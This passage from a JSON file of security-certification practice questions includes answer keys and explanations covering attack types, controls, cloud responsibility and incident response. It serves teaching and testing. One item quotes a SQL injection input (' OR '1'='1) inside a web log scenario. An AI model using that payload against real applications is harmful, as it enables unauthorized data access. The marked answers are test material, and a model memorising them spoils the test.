1.4"},{"id":"r018","type":"mcq-single","domain":"1.0","obj":"1.4","stem":"Forensic analysts discover that an insider exfiltrated design data by embedding it inside ordinary-looking JPEG holiday photos posted to social media. Which technique did the insider use?","options":[{"id":"A","text":"Steganography","correct":true},{"id":"B","text":"Image hashing","correct":false},{"id":"C","text":"PNG warping","correct":false},{"id":"D","text":"Image blocking","correct":false}],"explanation":"Steganography hides data within other files like images without visible changes.","reference":"Objective 1.4"},{"id":"r019","type":"mcq-single","domain":"5.0","obj":"5.6","stem":"After a wave of vishing calls tricked help-desk staff into resetting executive passwords, leadership wants the MOST effective long-term mitigation. Which control should the CISO prioritize?","options":[{"id":"A","text":"Add a second perimeter firewall and tighten inbound rules","correct":false},{"id":"B","text":"Require all help-desk staff to connect through the corporate VPN","correct":false},{"id":"C","text":"Increase the minimum password length to 16 characters","correct":false},{"id":"D","text":"Targeted security awareness training with simulated calls","correct":true}],"explanation":"Recurring, scenario-driven awareness training is the only control that directly hardens the human decision attackers exploited.","reference":"Objective 5.6"},{"id":"r020","type":"mcq-single","domain":"2.0","obj":"2.4","stem":"Users at a coffee shop report certificate warnings when visiting the corporate portal. Analysis shows a device on the same Wi-Fi was intercepting and relaying traffic between users and the portal. Which attack occurred?","options":[{"id":"A","text":"Phishing","correct":false},{"id":"B","text":"On-path (Man-in-the-Middle)","correct":true},{"id":"C","text":"SQL Injection","correct":false},{"id":"D","text":"Cross-Site Scripting","correct":false}],"explanation":"An on-path attack positions the attacker between two parties to intercept communications.","reference":"Objective 2.4"},{"id":"r021","type":"mcq-single","domain":"2.0","obj":"2.1","stem":"Threat intelligence reports a group that deploys ransomware against hospitals, negotiates payments in cryptocurrency and runs an affiliate program. Which threat actor type BEST matches this group?","options":[{"id":"A","text":"Organized crime","correct":true},{"id":"B","text":"Hacktivist","correct":false},{"id":"C","text":"Nation state","correct":false},{"id":"D","text":"Shadow IT","correct":false}],"explanation":"Organized crime groups are primarily motivated by financial gain through ransomware, fraud, etc.","reference":"Objective 2.1"},{"id":"r022","type":"mcq-single","domain":"2.0","obj":"2.1","stem":"A group defaces corporate websites to protest an environmental policy. Which threat actor motivation BEST fits this activity?","options":[{"id":"A","text":"Hacktivist","correct":true},{"id":"B","text":"Organized crime","correct":false},{"id":"C","text":"Nation state","correct":false},{"id":"D","text":"Insider","correct":false}],"explanation":"Hacktivists are motivated by ideological or political causes rather than money, using attacks like website defacement and DDoS to send a message.","reference":"Objective 2.1"},{"id":"r023","type":"mcq-single","domain":"2.0","obj":"2.2","stem":"A caller claiming to be the CFO, traveling and late for a board meeting, pressures the service desk to reset his MFA immediately. No ticket exists and the voice is unfamiliar. Which type of attack is this?","options":[{"id":"A","text":"Supply chain","correct":false},{"id":"B","text":"Social engineering","correct":true},{"id":"C","text":"Watering hole","correct":false},{"id":"D","text":"On-path","correct":false}],"explanation":"Social engineering manipulates people into performing actions or divulging information.","reference":"Objective 2.2"},{"id":"r024","type":"mcq-single","domain":"2.0","obj":"2.4","stem":"EDR flags a PowerShell process that loaded a payload directly into memory from a URL. Disk forensics finds no malicious files, and the activity vanished after a reboot. Which malware type is this?","options":[{"id":"A","text":"Fileless malware","correct":true},{"id":"B","text":"Ransomware","correct":false},{"id":"C","text":"Logic bomb","correct":false},{"id":"D","text":"Adware","correct":false}],"explanation":"Fileless malware operates in memory using legitimate tools, making it harder to detect.","reference":"Objective 2.4"},{"id":"r025","type":"mcq-single","domain":"2.0","obj":"2.4","stem":"An SSH server log shows 445 failed logins for the root account within ten minutes, all from a single IP address cycling through different passwords. Which attack does this indicate?","options":[{"id":"A","text":"Brute force","correct":true},{"id":"B","text":"Password spraying","correct":false},{"id":"C","text":"Downgrade attack","correct":false},{"id":"D","text":"DDoS","correct":false}],"explanation":"Brute force attacks systematically try many passwords against a single account.","reference":"Objective 2.4"},{"id":"r026","type":"mcq-single","domain":"2.0","obj":"2.2","stem":"A remote employee receives a text message claiming to be from IT, warning that her mailbox will be locked unless she signs in through the included short link. Which attack is this?","options":[{"id":"A","text":"Brute force","correct":false},{"id":"B","text":"Smishing","correct":true},{"id":"C","text":"Watering hole","correct":false},{"id":"D","text":"Typosquatting","correct":false}],"explanation":"Smishing is phishing via SMS text messages with malicious links.","reference":"Objective 2.2"},{"id":"r027","type":"mcq-single","domain":"2.0","obj":"2.4","stem":"A web server log shows a request to the product search page with the parameter q=USER77' OR '1'='1 followed by a response containing every customer record. Which attack was attempted?","options":[{"id":"A","text":"SQL injection","correct":true},{"id":"B","text":"Cross-site scripting","correct":false},{"id":"C","text":"Buffer overflow","correct":false},{"id":"D","text":"SSL stripping","correct":false}],"explanation":"The ' OR '1'='1 syntax is a classic SQL injection attack attempting to bypass authentication.","reference":"Objective 2.4"},{"id":"r028","type":"mcq-single","domain":"2.0","obj":"2.2","stem":"Attackers compromised the build server of a popular network-monitoring vendor and inserted a backdoor into a signed update, which thousands of customers then installed. Which attack is this?","options":[{"id":"A","text":"Watering hole","correct":false},{"id":"B","text":"Supply chain attack","correct":true},{"id":"C","text":"Phishing","correct":false},{"id":"D","text":"Brute force","correct":false}],"explanation":"Supply chain attacks compromise software during development or distribution.","reference":"Objective 2.2"},{"id":"r029","type":"mcq-single","domain":"2.0","obj":"2.4","stem":"Responders find an intruder ran PowerShell, WMI and certutil for every step instead of dropping custom executables, so the activity blended in with normal admin work. What does this living-off-the-land approach rely on?","options":[{"id":"A","text":"Custom malware binaries compiled for each target","correct":false},{"id":"B","text":"Physical access to plant hardware keyloggers","correct":false},{"id":"C","text":"Legitimate system tools (PowerShell, WMI)","correct":true},{"id":"D","text":"A chain of unpatched zero-day exploits in the kernel","correct":false}],"explanation":"Living off the land attacks use built-in OS tools to avoid antimalware detection.","reference":"Objective 2.4"},{"id":"r030","type":"mcq-single","domain":"2.0","obj":"2.4","stem":"A SaaS provider sees thousands of successful logins from new IPs using valid email/password pairs leaked in an unrelated breach. Which attack BEST describes this activity?","options":[{"id":"A","text":"Credential stuffing","correct":true},{"id":"B","text":"Brute force","correct":false},{"id":"C","text":"Password spraying","correct":false},{"id":"D","text":"Pass-the-hash","correct":false}],"explanation":"Reusing known-good credential pairs from another breach against a different service is the textbook definition of credential stuffing.","reference":"Objective 2.4"},{"id":"r031","type":"mcq-single","domain":"2.0","obj":"2.4","stem":"A fuzzing test sends an oversized value to an API field, and the service crashes in a way that overwrites adjacent memory and lets the tester run arbitrary code. Which vulnerability was exploited?","options":[{"id":"A","text":"Buffer overflow","correct":true},{"id":"B","text":"Replay attack","correct":false},{"id":"C","text":"Cross-site scripting","correct":false},{"id":"D","text":"DDoS","correct":false}],"explanation":"Buffer overflow occurs when input exceeds allocated memory, potentially allowing code execution.","reference":"Objective 2.4"},{"id":"r032","type":"mcq-single","domain":"2.0","obj":"2.5","stem":"A code review finds that the login form builds SQL statements by concatenating user input. The developers ask for the MOST effective fix. Which should the security team recommend?","options":[{"id":"A","text":"Enforcing TLS 1.3 between the browser and the server","correct":false},{"id":"B","text":"Rate limiting login requests per source IP address","correct":false},{"id":"C","text":"Input validation and parameterized queries","correct":true},{"id":"D","text":"Shorter session timeouts and re-authentication","correct":false}],"explanation":"Input validation and parameterized queries prevent malicious input from being executed as code.","reference":"Objective 2.5"},{"id":"r033","type":"mcq-single","domain":"2.0","obj":"2.4","stem":"Several users who type the bank's correct URL are sent to an IP address that is not the bank's. The local recursive resolver is found to have a forged record cached. Which attack is this?","options":[{"id":"A","text":"Deauthentication","correct":false},{"id":"B","text":"DNS poisoning","correct":true},{"id":"C","text":"DDoS","correct":false},{"id":"D","text":"Buffer overflow","correct":false}],"explanation":"DNS poisoning modifies DNS records to redirect users to a malicious IP address.","reference":"Objective 2.4"},{"id":"r034","type":"mcq-single","domain":"2.0","obj":"2.4","stem":"A user on hotel Wi-Fi gets a NET::ERR_CERT_INVALID error when browsing to a site that normally loads without warnings. The certificate presented was issued by an unknown authority. Which attack is MOST likely?","options":[{"id":"A","text":"Brute force","correct":false},{"id":"B","text":"DoS","correct":false},{"id":"C","text":"On-path","correct":true},{"id":"D","text":"Deauthentication","correct":false}],"explanation":"Certificate errors often indicate an on-path attack intercepting and replacing the certificate.","reference":"Objective 2.4"},{"id":"r035","type":"mcq-single","domain":"2.0","obj":"2.4","stem":"A retailer's checkout servers become unreachable during a sale. Traffic analysis shows crafted packets arriving from tens of thousands of compromised home routers at once. Which attack is this?","options":[{"id":"A","text":"Privilege escalation","correct":false},{"id":"B","text":"SQL injection","correct":false},{"id":"C","text":"Replay attack","correct":false},{"id":"D","text":"DDoS","correct":true}],"explanation":"DDoS uses multiple remote devices to overwhelm a server with traffic.","reference":"Objective 2.4"},{"id":"r036","type":"mcq-single","domain":"2.0","obj":"2.1","stem":"A defense contractor discovers an intruder who kept covert access for 14 months, used custom tooling and moved carefully to collect engineering data. Which description BEST characterizes this advanced persistent threat?","options":[{"id":"A","text":"Automated scanning tools","correct":false},{"id":"B","text":"Opportunistic script kiddie attacks","correct":false},{"id":"C","text":"DoS campaigns","correct":false},{"id":"D","text":"Long-term, targeted, well-funded attacks","correct":true}],"explanation":"APTs are sophisticated, long-term, targeted attacks typically backed by nation states.","reference":"Objective 2.1"},{"id":"r037","type":"mcq-single","domain":"2.0","obj":"2.3","stem":"Within a day of installing new wireless access points, attackers joined the corporate WLAN. The investigation finds the APs still used vendor default admin passwords and an open management interface. What is the root cause?","options":[{"id":"A","text":"Race condition","correct":false},{"id":"B","text":"Jailbreaking","correct":false},{"id":"C","text":"Misconfiguration","correct":true},{"id":"D","text":"Impersonation","correct":false}],"explanation":"Rapid compromise after deployment usually indicates misconfiguration of security settings.","reference":"Objective 2.3"},{"id":"r038","type":"mcq-single","domain":"2.0","obj":"2.3","stem":"A vulnerability scan reports a critical flaw in an Internet-facing firewall. The vendor states the model no longer receives security updates and recommends a replacement. Which term describes this vulnerability?","options":[{"id":"A","text":"Improper input handling","correct":false},{"id":"B","text":"End-of-life","correct":true},{"id":"C","text":"Insufficient logging","correct":false},{"id":"D","text":"Default credentials","correct":false}],"explanation":"End-of-life means the vendor no longer provides patches or support.","reference":"Objective 2.3"},{"id":"r039","type":"mcq-single","domain":"2.0","obj":"2.5","stem":"Before a release, the AppSec team runs a tool that inspects the source code for unsafe functions and tainted input without compiling or running the application. Which type of testing is this?","options":[{"id":"A","text":"Dynamic analysis","correct":false},{"id":"B","text":"Fuzzing","correct":false},{"id":"C","text":"Static analysis","correct":true},{"id":"D","text":"Penetration testing","correct":false}],"explanation":"Static analysis (SAST) reviews source code without executing it to find vulnerabilities.","reference":"Objective 2.5"},{"id":"r040","type":"mcq-single","domain":"2.0","obj":"2.4","stem":"A pen test report groups SQL injection, OS command injection and cross-site scripting findings under a single OWASP Top 10 category. Which category is it?","options":[{"id":"A","text":"Broken access control","correct":false},{"id":"B","text":"Security misconfiguration","correct":false},{"id":"C","text":"Injection","correct":true},{"id":"D","text":"Cryptographic failures","correct":false}],"explanation":"Injection vulnerabilities (SQLi, XSS) are a major OWASP Top 10 category.","reference":"Objective 2.4"},{"id":"r041","type":"mcq-single","domain":"2.0","obj":"2.5","stem":"A SOC analyst copies a suspicious attachment from a quarantined mailbox and detonates it in an isolated sandbox to observe its network callbacks and file activity. Which incident response activity is the analyst performing?","options":[{"id":"A","text":"Eradication","correct":false},{"id":"B","text":"Analysis","correct":true},{"id":"C","text":"Recovery","correct":false},{"id":"D","text":"Containment","correct":false}],"explanation":"Detonating a sample in a sandbox to observe its behaviour is analysis (NIST SP 800-61 detection and analysis). Containment would isolate affected systems; eradication removes the threat; recovery restores service.","reference":"Objective 2.5"},{"id":"r042","type":"mcq-single","domain":"2.0","obj":"2.2","stem":"An attacker takes over a real supplier's mailbox and replies within an existing invoice thread, asking accounts payable to send future payments to new bank details. Which attack is this?","options":[{"id":"A","text":"Business email compromise","correct":true},{"id":"B","text":"Typosquatting","correct":false},{"id":"C","text":"Watering hole","correct":false},{"id":"D","text":"Vishing","correct":false}],"explanation":"Using a genuine, compromised business mailbox to redirect payments is business email compromise. Typosquatting relies on look-alike domains, a watering hole compromises a site the victims visit, and vishing uses voice calls.","reference":"Objective 2.2 - Human vectors and social engineering"},{"id":"r043","type":"mcq-single","domain":"3.0","obj":"3.1","stem":"A SOC manager wants a deception system in the DMZ that records attacker tools and TTPs without exposing real assets. Which deployment BEST meets this goal?","options":[{"id":"A","text":"A high-interaction honeypot","correct":true},{"id":"B","text":"A reverse proxy load balancer","correct":false},{"id":"C","text":"A WAF in detection mode","correct":false},{"id":"D","text":"A SIEM correlation rule","correct":false}],"explanation":"A high-interaction honeypot is purpose-built to lure and instrument attacker behavior in isolation from production.","reference":"Objective 3.1"},{"id":"r044","type":"mcq-single","domain":"3.0","obj":"3.4","stem":"A county is designing the network for its 911 ambulance dispatch center. Which attribute should be prioritized above all others?","options":[{"id":"A","text":"Integration costs","correct":false},{"id":"B","text":"System availability","correct":true},{"id":"C","text":"Patch availability","correct":false},{"id":"D","text":"Power usage","correct":false}],"explanation":"For emergency services, system availability is the highest priority.","reference":"Objective 3.4"},{"id":"r045","type":"mcq-single","domain":"3.0","obj":"3.1","stem":"A colocation provider wants each person entering the data hall to be stopped between two interlocking doors so a guard can check their credentials before the inner door opens. Which control is this?","options":[{"id":"A","text":"Video surveillance","correct":false},{"id":"B","text":"Pressure sensors","correct":false},{"id":"C","text":"Access control vestibule","correct":true},{"id":"D","text":"Bollards","correct":false}],"explanation":"An access control vestibule forces individuals to authenticate before proceeding.","reference":"Objective 3.1"},{"id":"r046","type":"mcq-single","domain":"3.0","obj":"3.1","stem":"The facilities team is concerned that delivery trucks backing into the loading bay could strike the outdoor backup generator. Which physical control BEST protects it?","options":[{"id":"A","text":"Speed bump","correct":false},{"id":"B","text":"Bollards","correct":true},{"id":"C","text":"Access control vestibule","correct":false},{"id":"D","text":"Chain-link fence","correct":false}],"explanation":"Bollards are sturdy vertical posts designed to prevent vehicle access.","reference":"Objective 3.1"},{"id":"r047","type":"mcq-single","domain":"3.0","obj":"3.1","stem":"A new help desk technician is given only the permissions needed to reset passwords and unlock accounts, not domain admin rights. Which principle is being applied?","options":[{"id":"A","text":"Separation of duties","correct":false},{"id":"B","text":"Defense in depth","correct":false},{"id":"C","text":"Least privilege","correct":true},{"id":"D","text":"Zero trust","correct":false}],"explanation":"Least privilege limits access rights to the bare minimum for the job function.","reference":"Objective 3.1"},{"id":"r048","type":"mcq-single","domain":"3.0","obj":"3.1","stem":"An e-commerce site places a load balancer in front of its web servers. Apart from performance, which security benefit does this provide during a traffic flood?","options":[{"id":"A","text":"Encryption of stored session data at rest","correct":false},{"id":"B","text":"Inline antivirus scanning of uploaded files","correct":false},{"id":"C","text":"Automatic certificate revocation when a node fails","correct":false},{"id":"D","text":"DDoS mitigation through traffic distribution","correct":true}],"explanation":"Load balancers distribute traffic across servers, helping mitigate DDoS attacks.","reference":"Objective 3.1"},{"id":"r049","type":"mcq-single","domain":"3.0","obj":"3.1","stem":"A water utility's SCADA historian must have no physical or wireless connection to any other network, and data is moved to it only by approved removable media. Which isolation method is this?","options":[{"id":"A","text":"Air gap","correct":true},{"id":"B","text":"DMZ","correct":false},{"id":"C","text":"VLAN","correct":false},{"id":"D","text":"VPN","correct":false}],"explanation":"An air gap physically isolates a system from all other networks including the internet.","reference":"Objective 3.1"},{"id":"r050","type":"mcq-single","domain":"3.0","obj":"3.2","stem":"After a rootkit replaced the bootloader on several laptops, IT enabled UEFI Secure Boot so firmware checks the digital signature of the bootloader and kernel before they load. What does Secure Boot prevent?","options":[{"id":"A","text":"Unauthorized OS and bootloader modifications","correct":true},{"id":"B","text":"Remote network attacks against open services","correct":false},{"id":"C","text":"SQL injection against applications on the host","correct":false},{"id":"D","text":"Physical tampering with the laptop's chassis","correct":false}],"explanation":"Secure Boot verifies digital signatures of bootloader and OS to prevent tampering.","reference":"Objective 3.2"},{"id":"r051","type":"mcq-single","domain":"3.0","obj":"3.2","stem":"A mobile payments app must process biometric templates and cryptographic keys in a protected area of the processor that the main operating system cannot read, even if it is compromised. Which technology provides this?","options":[{"id":"A","text":"GPU","correct":false},{"id":"B","text":"RAID controller","correct":false},{"id":"C","text":"Secure enclave","correct":true},{"id":"D","text":"NIC","correct":false}],"explanation":"Secure enclaves and TPMs provide hardware-isolated environments for crypto operations.","reference":"Objective 3.2"},{"id":"r052","type":"mcq-single","domain":"3.0","obj":"3.2","stem":"An engineer needs to keep finance and guest Wi-Fi traffic on the same physical switches but in separate broadcast domains with no inter-domain traffic by default. Which control BEST achieves this?","options":[{"id":"A","text":"Configure separate VLANs with no inter-VLAN routing","correct":true},{"id":"B","text":"Apply 802.1X port authentication","correct":false},{"id":"C","text":"Enable WPA3-Enterprise on the SSID","correct":false},{"id":"D","text":"Add a host-based firewall on each laptop","correct":false}],"explanation":"VLANs logically split a switched network into isolated broadcast domains without new cabling.","reference":"Objective 3.2"},{"id":"r053","type":"mcq-single","domain":"3.0","obj":"3.1","stem":"A company moves its web servers to IaaS virtual machines. The provider manages the physical hosts and hypervisor. Who is responsible for patching the guest operating systems?","options":[{"id":"A","text":"Customer","correct":true},{"id":"B","text":"Cloud provider","correct":false},{"id":"C","text":"Both equally","correct":false},{"id":"D","text":"Neither","correct":false}],"explanation":"In IaaS, the customer is responsible for OS patching on their virtual machines.","reference":"Objective 3.1"},{"id":"r054","type":"mcq-single","domain":"3.0","obj":"3.1","stem":"A dev team is moving microservices to Kubernetes and asks security to flag the MOST container-specific risk to address first. Which should top the list?","options":[{"id":"A","text":"Rack cabling and labelling standards in the data center","correct":false},{"id":"B","text":"UPS battery runtime for the cluster's nodes","correct":false},{"id":"C","text":"Generator fuel reserves for an extended outage","correct":false},{"id":"D","text":"Vulnerable base images and container-escape exploits","correct":true}],"explanation":"Compromised base images and kernel-level escapes are the dominant attack surface unique to containerized workloads.","reference":"Objective 3.1"},{"id":"r055","type":"mcq-single","domain":"3.0","obj":"3.1","stem":"A team deploys business logic as serverless functions. The provider manages the runtime, OS and hardware. Which element remains the customer's responsibility to secure?","options":[{"id":"A","text":"Physical servers","correct":false},{"id":"B","text":"OS patches","correct":false},{"id":"C","text":"Application code and data","correct":true},{"id":"D","text":"Network infrastructure","correct":false}],"explanation":"In serverless (FaaS), the customer only manages application code and data.","reference":"Objective 3.1"},{"id":"r056","type":"mcq-single","domain":"3.0","obj":"3.2","stem":"After ransomware spread from a single infected kiosk to the finance servers, the network team plans to split the flat network so systems can communicate only where business requires it. Which technique is this?","options":[{"id":"A","text":"Port mirroring","correct":false},{"id":"B","text":"Network segmentation","correct":true},{"id":"C","text":"Load balancing","correct":false},{"id":"D","text":"QoS","correct":false}],"explanation":"Network segmentation limits lateral movement by isolating network segments.","reference":"Objective 3.2"},{"id":"r057","type":"mcq-single","domain":"3.0","obj":"3.3","stem":"An HR database encrypts only the Social Security number and salary fields for each employee, while names and office locations remain in plaintext for the directory. Which encryption approach is this?","options":[{"id":"A","text":"Full-disk","correct":false},{"id":"B","text":"Asymmetric","correct":false},{"id":"C","text":"Key escrow","correct":false},{"id":"D","text":"Record","correct":true}],"explanation":"Record-level encryption encrypts specific records while leaving others in plaintext.","reference":"Objective 3.3"},{"id":"r058","type":"mcq-single","domain":"3.0","obj":"3.4","stem":"A database server keeps losing data integrity when the building experiences sudden power cuts. The DBA wants pending writes logged so the database can replay or roll back them after a crash. Which feature helps MOST?","options":[{"id":"A","text":"Encryption","correct":false},{"id":"B","text":"Journaling","correct":true},{"id":"C","text":"Off-site backups","correct":false},{"id":"D","text":"Replication","correct":false}],"explanation":"Journaling maintains a log of changes that can be replayed to recover from unexpected shutdowns.","reference":"Objective 3.4"},{"id":"r059","type":"mcq-single","domain":"3.0","obj":"3.3","stem":"A sales rep's laptop is stolen from a car while powered off. The company wants assurance that nothing on the drive, including the OS and swap file, can be read. Which encryption should have been enabled?","options":[{"id":"A","text":"Volume-level","correct":false},{"id":"B","text":"Full-disk encryption","correct":true},{"id":"C","text":"File-level","correct":false},{"id":"D","text":"Partition-level","correct":false}],"explanation":"Full-disk encryption protects all data when the device is off or locked.","reference":"Objective 3.3"},{"id":"r060","type":"mcq-single","domain":"3.0","obj":"3.2","stem":"A cloud provider wants to reconfigure thousands of virtual switches and routing paths through an API from a central controller instead of logging into each device. Which technology enables this?","options":[{"id":"A","text":"MPLS","correct":false},{"id":"B","text":"ATM","correct":false},{"id":"C","text":"Token Ring","correct":false},{"id":"D","text":"SDN","correct":true}],"explanation":"SDN separates control plane from data plane, enabling centralized programmable management.","reference":"Objective 3.2"},{"id":"r061","type":"mcq-single","domain":"4.0","obj":"4.8","stem":"A new SOC is building its incident response capability from scratch. According to NIST SP 800-61, which phase MUST be completed before any incident occurs?","options":[{"id":"A","text":"Containment of the first incident","correct":false},{"id":"B","text":"Preparation (policies, tools, training)","correct":true},{"id":"C","text":"Eradication of detected malware","correct":false},{"id":"D","text":"Identification of indicators","correct":false}],"explanation":"Preparation establishes the people, process, and tooling on which every later IR phase depends.","reference":"Objective 4.8"},{"id":"r062","type":"mcq-single","domain":"4.0","obj":"4.9","stem":"The SOC needs to detect password-guessing attempts against employee accounts across the domain. Which log source will provide the MOST relevant data?","options":[{"id":"A","text":"Perimeter firewall logs of allowed and denied ports","correct":false},{"id":"B","text":"DNS query logs from the internal resolvers","correct":false},{"id":"C","text":"DHCP lease logs showing which IPs were assigned","correct":false},{"id":"D","text":"Authentication server logs","correct":true}],"explanation":"Authentication server logs record all login attempts for brute force detection.","reference":"Objective 4.9"},{"id":"r063","type":"mcq-single","domain":"4.0","obj":"4.4","stem":"Before an engagement, a contracted tester compiles employee names from LinkedIn, DNS records and job postings without sending any traffic to the client's network. Which activity is this?","options":[{"id":"A","text":"Passive reconnaissance","correct":true},{"id":"B","text":"Vulnerability scanning","correct":false},{"id":"C","text":"Supply chain analysis","correct":false},{"id":"D","text":"Regulatory audit","correct":false}],"explanation":"Passive reconnaissance gathers info from public sources without interacting with targets.","reference":"Objective 4.4"},{"id":"r064","type":"mcq-single","domain":"4.0","obj":"4.3","stem":"Procurement is comparing two storage arrays and wants the metric that predicts the average time each array will run before a hardware component fails. Which metric should they compare?","options":[{"id":"A","text":"MTBF","correct":true},{"id":"B","text":"RTO","correct":false},{"id":"C","text":"MTTR","correct":false},{"id":"D","text":"RPO","correct":false}],"explanation":"MTBF (Mean Time Between Failures) measures expected time between hardware failures.","reference":"Objective 4.3"},{"id":"r065","type":"mcq-single","domain":"4.0","obj":"4.3","stem":"A critical vulnerability affecting the company's VPN appliance was published last week, but this morning's vulnerability scan reports the appliance as clean. The appliance is confirmed vulnerable. What does the scan result represent?","options":[{"id":"A","text":"Exploit","correct":false},{"id":"B","text":"Compensating controls","correct":false},{"id":"C","text":"Zero-day attack","correct":false},{"id":"D","text":"False negative","correct":true}],"explanation":"A false negative occurs when a scanner fails to detect a known vulnerability.","reference":"Objective 4.3"},{"id":"r066","type":"mcq-single","domain":"4.0","obj":"4.1","stem":"A network admin needs to manage remote Linux routers from home over the Internet, and the audit team prohibits sending credentials in cleartext. Which protocol should be used?","options":[{"id":"A","text":"Telnet","correct":false},{"id":"B","text":"FTP","correct":false},{"id":"C","text":"SSH","correct":true},{"id":"D","text":"SNMP","correct":false}],"explanation":"SSH encrypts the session for remote CLI access. Telnet transmits in cleartext.","reference":"Objective 4.1"},{"id":"r067","type":"mcq-single","domain":"4.0","obj":"4.8","stem":"A help desk technician notices an employee's workstation encrypting files on a shared drive and displaying a ransom note. What should the technician do FIRST?","options":[{"id":"A","text":"Isolate from network","correct":true},{"id":"B","text":"Wipe and reimage","correct":false},{"id":"C","text":"Notify law enforcement","correct":false},{"id":"D","text":"Update antivirus","correct":false}],"explanation":"Isolating prevents further damage while preserving evidence for investigation.","reference":"Objective 4.8"},{"id":"r068","type":"mcq-single","domain":"4.0","obj":"4.7","stem":"A SOC wants a platform that ingests alerts, runs playbooks to enrich indicators and automatically quarantines hosts, reducing analysts' manual work. What is this category of platform called?","options":[{"id":"A","text":"Security Orchestration, Automation, and Response","correct":true},{"id":"B","text":"System Operations and Risk Analysis","correct":false},{"id":"C","text":"Security Operations and Auditing Report","correct":false},{"id":"D","text":"Standard Operating Automated Response","correct":false}],"explanation":"SOAR platforms orchestrate security tools, automate tasks, and streamline IR.","reference":"Objective 4.7"},{"id":"r069","type":"mcq-single","domain":"4.0","obj":"4.4","stem":"An analyst forms a hypothesis that an attacker is using DNS tunneling and searches historical logs for evidence, even though no alert has fired. What distinguishes this activity from SIEM monitoring?","options":[{"id":"A","text":"It relies only on signature matches from threat feeds","correct":false},{"id":"B","text":"Proactively searches for threats evading automated tools","correct":true},{"id":"C","text":"It replaces the SIEM and its correlation rules entirely","correct":false},{"id":"D","text":"It runs automatically with no human analyst involved","correct":false}],"explanation":"Threat hunting proactively searches for threats that automated tools may miss.","reference":"Objective 4.4"},{"id":"r070","type":"mcq-single","domain":"4.0","obj":"4.3","stem":"A bank hires a firm to test its external defenses. The testers receive no network diagrams, credentials or source code and must start from the public company name only. Which type of test is this?","options":[{"id":"A","text":"Black box","correct":true},{"id":"B","text":"White box","correct":false},{"id":"C","text":"Gray box","correct":false},{"id":"D","text":"Blue box","correct":false}],"explanation":"Black box testing simulates a real attack with no prior knowledge of the target.","reference":"Objective 4.3"},{"id":"r071","type":"mcq-single","domain":"4.0","obj":"4.8","stem":"After a malware outbreak was contained and removed, an admin restores an infected server from a known-good image, applies patches and returns it to production while monitoring closely. Which incident response phase is this?","options":[{"id":"A","text":"Lessons learned","correct":false},{"id":"B","text":"Detection","correct":false},{"id":"C","text":"Recovery","correct":true},{"id":"D","text":"Containment","correct":false}],"explanation":"Re-imaging to restore a known-good state is part of the Recovery phase.","reference":"Objective 4.8"},{"id":"r072","type":"mcq-single","domain":"4.0","obj":"4.1","stem":"A Linux admin downloads an ISO from a mirror site. The project's page lists a SHA-256 value, and the admin computes the same hash on the downloaded file. What does a matching hash confirm?","options":[{"id":"A","text":"File integrity during transfer","correct":true},{"id":"B","text":"The download also contained the key needed to decrypt it","correct":false},{"id":"C","text":"The mirror site is the project's authentic server","correct":false},{"id":"D","text":"The ISO has been scanned and contains no malware","correct":false}],"explanation":"Comparing the SHA256 hash verifies the file was not corrupted during download.","reference":"Objective 4.1"},{"id":"r073","type":"mcq-single","domain":"4.0","obj":"4.3","stem":"A researcher discovers a critical flaw in a vendor product. Which approach to disclosure is considered responsible disclosure?","options":[{"id":"A","text":"Privately notify the vendor and wait an agreed window before publishing","correct":true},{"id":"B","text":"Publish a full proof of concept immediately so users can protect themselves","correct":false},{"id":"C","text":"Sell the exploit through a broker and notify the vendor afterwards","correct":false},{"id":"D","text":"Report it to the vendor only if the vendor offers a bug bounty first","correct":false}],"explanation":"Responsible disclosure gives the vendor a defined window to patch before public release.","reference":"Objective 4.3"},{"id":"r074","type":"mcq-single","domain":"4.0","obj":"4.8","stem":"After containing a ransomware incident, leadership asks the IR lead what root cause analysis should accomplish. Which BEST states the goal?","options":[{"id":"A","text":"Identify which staff members were responsible so they can be disciplined","correct":false},{"id":"B","text":"Calculate total financial losses for the cyber-insurance claim","correct":false},{"id":"C","text":"Shorten restoration time by documenting the recovery steps","correct":false},{"id":"D","text":"Determine the underlying cause so the same incident cannot recur","correct":true}],"explanation":"RCA exists to eliminate the originating weakness, not assign blame or measure cost.","reference":"Objective 4.8"},{"id":"r075","type":"mcq-single","domain":"4.0","obj":"4.7","stem":"A help desk configures its ticketing system to automatically page the on-call security analyst whenever a ticket mentions a suspected phishing link. Which automation use case is this?","options":[{"id":"A","text":"Escalation","correct":true},{"id":"B","text":"Guard rails","correct":false},{"id":"C","text":"Continuous integration","correct":false},{"id":"D","text":"Resource provisioning","correct":false}],"explanation":"Automated escalation improves response time by routing events to appropriate teams.","reference":"Objective 4.7"},{"id":"r076","type":"mcq-single","domain":"4.0","obj":"4.6","stem":"After attackers bypassed SMS codes using a reverse-proxy phishing kit, the CISO wants the MFA method most resistant to phishing for executives. Which should be selected?","options":[{"id":"A","text":"FIDO2 hardware key","correct":true},{"id":"B","text":"SMS OTP","correct":false},{"id":"C","text":"Email OTP","correct":false},{"id":"D","text":"Push notification with number matching","correct":false}],"explanation":"FIDO2 hardware keys use cryptographic challenge-response bound to the origin, immune to phishing.","reference":"Objective 4.6"},{"id":"r077","type":"mcq-single","domain":"4.0","obj":"4.6","stem":"A defense agency labels documents Top Secret, Secret and Confidential, and the operating system grants access only when a user's clearance matches the label. Users cannot change these permissions. Which access control model is this?","options":[{"id":"A","text":"MAC","correct":true},{"id":"B","text":"RBAC","correct":false},{"id":"C","text":"DAC","correct":false},{"id":"D","text":"ABAC","correct":false}],"explanation":"MAC uses classification labels assigned by administrators. Users cannot change permissions.","reference":"Objective 4.6"},{"id":"r078","type":"mcq-single","domain":"4.0","obj":"4.6","stem":"Network engineers want to centralize authentication for router and switch administration. The security team requires the entire authentication payload to be encrypted and command-level authorization. Which protocol should be used?","options":[{"id":"A","text":"LDAP","correct":false},{"id":"B","text":"OAuth","correct":false},{"id":"C","text":"TACACS+","correct":true},{"id":"D","text":"Kerberos","correct":false}],"explanation":"TACACS+ encrypts the entire authentication session; RADIUS only encrypts the password.","reference":"Objective 4.6"},{"id":"r079","type":"mcq-single","domain":"4.0","obj":"4.6","stem":"Database admins currently hold permanent domain admin rights. The CISO introduces just-in-time access so rights are granted for an approved window and removed automatically. What does JIT access provide?","options":[{"id":"A","text":"Permanent administrator rights for named DBAs","correct":false},{"id":"B","text":"Read-only database access for all administrators","correct":false},{"id":"C","text":"A shared admin account with a rotated password","correct":false},{"id":"D","text":"Temporary elevated privileges only when needed","correct":true}],"explanation":"JIT access grants temporary elevated privileges for a limited time, reducing attack surface.","reference":"Objective 